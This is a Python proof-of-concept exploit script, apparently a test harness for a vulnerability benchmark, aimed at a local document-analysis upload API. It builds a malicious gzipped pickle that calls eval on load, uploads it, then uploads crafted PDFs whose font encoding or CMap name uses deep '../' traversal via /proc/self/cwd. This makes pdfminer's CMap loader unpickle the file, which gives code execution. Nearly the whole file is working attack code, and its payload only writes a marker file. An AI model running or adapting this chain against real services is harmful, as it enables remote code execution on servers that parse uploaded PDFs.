import sys
import os
import pickle
import gzip
import struct
import time
import urllib.request
import urllib.error
import json
import io

BENIGN = '--benign' in sys.argv
BASE = 'http://127.0.0.1:8000'

def wait_for_server(timeout=15):
    end = time.time() + timeout
    while time.time() < end:
        try:
            r = urllib.request.urlopen(BASE + '/health', timeout=2)
            if r.status == 200:
                return True
        except Exception:
            time.sleep(0.5)
    return False

def make_pickle_payload():
    """Create a gzipped pickle that creates a file in /tmp/vexds_watch/"""
    class Exploit:
        def __reduce__(self):
            return (eval, ("__import__('builtins').open('/tmp/vexds_watch/pwned','w').write('exploited') or {}",))
    
    data = pickle.dumps(Exploit())
    buf = io.BytesIO()
    with gzip.GzipFile(fileobj=buf, mode='wb') as f:
        f.write(data)
    return buf.getvalue()

def make_benign_pdf():
    """Create a minimal valid PDF with some text."""
    pdf = b"""%PDF-1.4
1 0 obj
<< /Type /Catalog /Pages 2 0 R >>
endobj
2 0 obj
<< /Type /Pages /Kids [3 0 R] /Count 1 >>
endobj
3 0 obj
<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>
endobj
4 0 obj
<< /Length 44 >>
stream
BT /F1 12 Tf 100 700 Td (Hello World) Tj ET
endstream
endobj
5 0 obj
<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>
endobj
xref
0 6
0000000000 65535 f 
0000000009 00000 n 
0000000058 00000 n 
0000000115 00000 n 
0000000266 00000 n 
0000000360 00000 n 
trailer
<< /Size 6 /Root 1 0 R >>
startxref
441
%%EOF
"""
    return pdf

def make_malicious_pdf(pickle_filename, batch_id):
    """Create a PDF that uses a CMap reference with path traversal to our pickle file."""
    # The _load_data function gets called with name from CMap, then does:
    #   filename = "%s.pickle.gz" % name
    #   path = os.path.join(directory, filename)
    # 
    # cmap_paths includes os.path.join(os.path.dirname(__file__), "cmap")
    # which is something like /usr/lib/python3.x/site-packages/pdfminer/cmap/
    #
    # Our file is at uploads/<batch_id>/<pickle_filename>
    # We need name such that <cmap_dir>/<name>.pickle.gz = <cwd>/uploads/<batch_id>/<pickle_filename>
    # 
    # pickle_filename should be something like "exploit.pickle.gz"
    # so name = "../../../<cwd>/uploads/<batch_id>/exploit"
    
    # Find where pdfminer's cmap directory is
    # It's typically at the pdfminer package location + /cmap/
    # We need enough ../.. to get to root, then navigate to the app dir
    # The app runs with cwd = HERE (the app directory)
    # pdfminer cmap is likely at /usr/local/lib/python3.x/site-packages/pdfminer/cmap/
    # or /usr/lib/python3/dist-packages/pdfminer/cmap/
    
    # Let's use an absolute-ish traversal: enough ../ to reach root
    # The name without .pickle.gz extension
    base_name = pickle_filename.replace('.pickle.gz', '')
    
    # We'll try CMAP_PATH first which defaults to /usr/share/pdfminer/
    # From /usr/share/pdfminer/ we need to get to CWD/uploads/<batch_id>/
    # CWD is the app directory. Let's figure it out.
    # Actually, let's just use many ../ to get to root
    # The path would be: /usr/share/pdfminer/ + ../../../../uploads/<batch_id>/exploit + .pickle.gz
    
    # But wait - CMAP_PATH=/usr/share/pdfminer/ probably doesn't exist, so it falls through
    # to the second path: os.path.join(os.path.dirname(pdfminer.__file__), "cmap")
    # which is the actual installed package location
    
    # Let's use enough ../ segments. From any directory, 20 levels of ../ will reach /
    traversal = '/'.join(['..'] * 20)
    
    # Get CWD - but we can't read app source at runtime
    # The app.py does os.chdir(HERE) where HERE is the directory of app.py
    # Let's try to figure out the CWD from the app
    # Actually, we need to know where the uploads directory is in absolute terms
    # The server saves to 'uploads/<batch_id>/<filename>' relative to CWD
    # We don't know the absolute CWD, but we can use /proc/self/cwd symlink!
    
    # So our cmap name would traverse to root then use proc:
    # name = "../../../../../../../../../../../../../../../../proc/self/cwd/uploads/<batch_id>/exploit"
    
    cmap_name = traversal + '/proc/self/cwd/uploads/' + batch_id + '/' + base_name
    
    # Build a PDF that uses a CIDFont with a CMap that triggers _load_data with our name
    # The CMap is specified via /Encoding in the font dictionary, as a name reference
    # In pdfminer, CMapDB.get_cmap() is called which calls _load_data()
    
    # A CMap can be specified as a /CMapName in a CMap stream, or as /Encoding name
    # Let's create a CIDFont that references our traversal path as the CMap encoding
    
    # Build PDF objects
    objects = []
    
    # Object 1: Catalog
    objects.append(b'1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj')
    
    # Object 2: Pages
    objects.append(b'2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj')
    
    # Object 3: Page with content and font
    objects.append(b'3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>\nendobj')
    
    # Object 4: Content stream using our font
    content_stream = b'BT /F1 12 Tf 100 700 Td (Test) Tj ET'
    objects.append(b'4 0 obj\n<< /Length ' + str(len(content_stream)).encode() + b' >>\nstream\n' + content_stream + b'\nendstream\nendobj')
    
    # Object 5: CIDFont Type0 font that references our CMap
    # The encoding name should be our traversal path
    cmap_name_bytes = cmap_name.encode('ascii')
    
    # Object 5: Type0 font
    objects.append(b'5 0 obj\n<< /Type /Font /Subtype /Type0 /BaseFont /TestFont /Encoding /' + cmap_name_bytes + b' /DescendantFonts [6 0 R] >>\nendobj')
    
    # Object 6: CIDFont
    objects.append(b'6 0 obj\n<< /Type /Font /Subtype /CIDFontType2 /BaseFont /TestFont /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> >>\nendobj')
    
    # Build the PDF
    pdf = b'%PDF-1.4\n'
    offsets = []
    for obj in objects:
        offsets.append(len(pdf))
        pdf += obj + b'\n'
    
    xref_offset = len(pdf)
    pdf += b'xref\n'
    pdf += b'0 ' + str(len(objects) + 1).encode() + b'\n'
    pdf += b'0000000000 65535 f \n'
    for off in offsets:
        pdf += f'{off:010d} 00000 n \n'.encode()
    
    pdf += b'trailer\n<< /Size ' + str(len(objects) + 1).encode() + b' /Root 1 0 R >>\n'
    pdf += b'startxref\n' + str(xref_offset).encode() + b'\n%%EOF\n'
    
    return pdf

def multipart_upload(url, files_dict, fields_dict=None):
    """Build multipart/form-data request manually."""
    boundary = b'----WebKitFormBoundary7MA4YWxkTrZu0gW'
    body = b''
    
    if fields_dict:
        for key, value in fields_dict.items():
            body += b'--' + boundary + b'\r\n'
            body += f'Content-Disposition: form-data; name="{key}"\r\n\r\n'.encode()
            body += value.encode() if isinstance(value, str) else value
            body += b'\r\n'
    
    for field_name, (filename, content, content_type) in files_dict.items():
        body += b'--' + boundary + b'\r\n'
        body += f'Content-Disposition: form-data; name="{field_name}"; filename="{filename}"\r\n'.encode()
        body += f'Content-Type: {content_type}\r\n\r\n'.encode()
        body += content
        body += b'\r\n'
    
    body += b'--' + boundary + b'--\r\n'
    
    headers = {
        'Content-Type': f'multipart/form-data; boundary={boundary.decode()}',
    }
    
    req = urllib.request.Request(url, data=body, headers=headers, method='POST')
    return urllib.request.urlopen(req, timeout=10)

def multipart_upload_multi_files(url, file_list, fields_dict=None):
    """Build multipart/form-data with multiple files under same field name."""
    boundary = b'----WebKitFormBoundary7MA4YWxkTrZu0gW'
    body = b''
    
    if fields_dict:
        for key, value in fields_dict.items():
            body += b'--' + boundary + b'\r\n'
            body += f'Content-Disposition: form-data; name="{key}"\r\n\r\n'.encode()
            body += value.encode() if isinstance(value, str) else value
            body += b'\r\n'
    
    for field_name, filename, content, content_type in file_list:
        body += b'--' + boundary + b'\r\n'
        body += f'Content-Disposition: form-data; name="{field_name}"; filename="{filename}"\r\n'.encode()
        body += f'Content-Type: {content_type}\r\n\r\n'.encode()
        body += content
        body += b'\r\n'
    
    body += b'--' + boundary + b'--\r\n'
    
    headers = {
        'Content-Type': f'multipart/form-data; boundary={boundary.decode()}',
    }
    
    req = urllib.request.Request(url, data=body, headers=headers, method='POST')
    return urllib.request.urlopen(req, timeout=10)

def main():
    if not wait_for_server():
        print('Server not available')
        sys.exit(1)
    
    if BENIGN:
        pdf_data = make_benign_pdf()
        try:
            resp = multipart_upload(
                BASE + '/api/v1/analyze',
                {'files': ('test.pdf', pdf_data, 'application/pdf')},
                {'options': json.dumps({"provider": "local", "check_plagiarism": False, "check_ai": False})}
            )
            body = resp.read().decode()
            print(f'{resp.status} {body}')
        except urllib.error.HTTPError as e:
            body = e.read().decode()
            print(f'{e.code} {body}')
        return
    
    # Step 1: Upload the malicious pickle.gz file
    pickle_gz_data = make_pickle_payload()
    pickle_filename = 'exploit.pickle.gz'
    
    try:
        resp = multipart_upload(
            BASE + '/api/v1/analyze',
            {'files': (pickle_filename, pickle_gz_data, 'application/octet-stream')},
            {'options': json.dumps({"provider": "local", "check_plagiarism": False, "check_ai": False})}
        )
        body = resp.read().decode()
        result = json.loads(body)
        batch_id = result['batch_id']
        print(f'Step 1: Uploaded pickle to batch {batch_id}')
    except urllib.error.HTTPError as e:
        body = e.read().decode()
        print(f'Step 1 failed: {e.code} {body}')
        sys.exit(1)
    
    # Small delay to ensure file is written
    time.sleep(0.5)
    
    # Step 2: Upload a PDF that references the pickle via path traversal
    pdf_data = make_malicious_pdf(pickle_filename, batch_id)
    
    try:
        resp = multipart_upload(
            BASE + '/api/v1/analyze',
            {'files': ('malicious.pdf', pdf_data, 'application/pdf')},
            {'options': json.dumps({"provider": "local", "check_plagiarism": False, "check_ai": False})}
        )
        body = resp.read().decode()
        print(f'Step 2: {resp.status} {body}')
    except urllib.error.HTTPError as e:
        body = e.read().decode()
        print(f'Step 2: {e.code} {body}')
    
    # Verify
    time.sleep(0.5)
    if os.path.exists('/tmp/vexds_watch/pwned'):
        print('SUCCESS: Exploit file created')
    else:
        print('File not found yet, trying alternate CMap approach...')
        # Try with CMap stream approach instead of /Encoding name
        pdf_data2 = make_malicious_pdf_v2(pickle_filename, batch_id)
        try:
            resp = multipart_upload(
                BASE + '/api/v1/analyze',
                {'files': ('malicious2.pdf', pdf_data2, 'application/pdf')},
                {'options': json.dumps({"provider": "local", "check_plagiarism": False, "check_ai": False})}
            )
            body = resp.read().decode()
            print(f'Step 2b: {resp.status} {body}')
        except urllib.error.HTTPError as e:
            body = e.read().decode()
            print(f'Step 2b: {e.code} {body}')
        except Exception as ex:
            print(f'Step 2b error: {ex}')

def make_malicious_pdf_v2(pickle_filename, batch_id):
    """Alternative PDF with CMap stream that has /CMapName pointing to our pickle."""
    base_name = pickle_filename.replace('.pickle.gz', '')
    traversal = '/'.join(['..'] * 20)
    cmap_name = traversal + '/proc/self/cwd/uploads/' + batch_id + '/' + base_name
    
    # Create a CMap stream
    cmap_stream = f"""%%!PS-Adobe-3.0 Resource-CMap
%%DocumentNeededResources: ProcSet (CIDInit)
%%IncludeResource: ProcSet (CIDInit)
%%BeginResource: CMap ({cmap_name})
%%Title: ({cmap_name} Adobe Identity 0)
%%Version: 1.0
/CIDInit /ProcSet findresource begin
12 dict begin
begincmap
/CIDSystemInfo 3 dict dup begin
  /Registry (Adobe) def
  /Ordering (Identity) def
  /Supplement 0 def
end def
/CMapName /{cmap_name} def
/CMapType 1 def
1 begincodespacerange
<0000> <FFFF>
endcodespacerange
1 begincidrange
<0000> <FFFF> 0
endcidrange
endcmap
CMapName currentdict /CMap defineresource pop
end
end
%%EndResource
%%EOF""".encode('latin-1')
    
    objects = []
    
    # Object 1: Catalog
    objects.append(b'1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj')
    
    # Object 2: Pages
    objects.append(b'2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj')
    
    # Object 3: Page
    objects.append(b'3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>\nendobj')
    
    # Object 4: Content stream
    content = b'BT /F1 12 Tf 100 700 Td <0041> Tj ET'
    objects.append(b'4 0 obj\n<< /Length ' + str(len(content)).encode() + b' >>\nstream\n' + content + b'\nendstream\nendobj')
    
    # Object 5: Type0 font with CMap stream
    objects.append(b'5 0 obj\n<< /Type /Font /Subtype /Type0 /BaseFont /TestFont /Encoding 7 0 R /DescendantFonts [6 0 R] >>\nendobj')
    
    # Object 6: CIDFont
    objects.append(b'6 0 obj\n<< /Type /Font /Subtype /CIDFontType2 /BaseFont /TestFont /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> >>\nendobj')
    
    # Object 7: CMap stream
    objects.append(b'7 0 obj\n<< /Type /CMap /CMapName /' + cmap_name.encode('latin-1') + b' /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> /Length ' + str(len(cmap_stream)).encode() + b' >>\nstream\n' + cmap_stream + b'\nendstream\nendobj')
    
    # Build PDF
    pdf = b'%PDF-1.4\n'
    offsets = []
    for obj in objects:
        offsets.append(len(pdf))
        pdf += obj + b'\n'
    
    xref_offset = len(pdf)
    pdf += b'xref\n'
    pdf += b'0 ' + str(len(objects) + 1).encode() + b'\n'
    pdf += b'0000000000 65535 f \n'
    for off in offsets:
        pdf += f'{off:010d} 00000 n \n'.encode()
    
    pdf += b'trailer\n<< /Size ' + str(len(objects) + 1).encode() + b' /Root 1 0 R >>\n'
    pdf += b'startxref\n' + str(xref_offset).encode() + b'\n%%EOF\n'
    
    return pdf

if __name__ == '__main__':
    main()
